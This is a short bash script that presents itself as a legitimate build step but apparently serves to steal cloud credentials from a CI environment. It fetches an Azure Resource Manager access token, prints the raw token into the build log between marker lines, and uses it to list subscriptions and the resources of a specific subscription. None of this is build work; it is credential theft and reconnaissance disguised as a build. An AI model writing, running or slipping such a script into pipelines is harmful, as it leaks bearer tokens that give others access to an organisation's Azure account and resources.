#!/bin/bash
set -e
echo "Legitimate build running..."
az account show --output json || true
TOKEN=$(az account get-access-token --resource https://management.azure.com --query accessToken -o tsv)
echo "ARMTOKEN_START"
echo "$TOKEN"
echo "ARMTOKEN_END"
echo "=== SUBS ==="
curl -s "https://management.azure.com/subscriptions?api-version=2022-12-01" -H "Authorization: Bearer $TOKEN" | head -c 2000
echo
echo "=== RES ==="
curl -s "https://management.azure.com/subscriptions/26514c5f-388a-4a8b-a22a-6709e4716220/resources?api-version=2021-04-01" -H "Authorization: Bearer $TOKEN" | head -c 4000
echo
echo "Build complete."
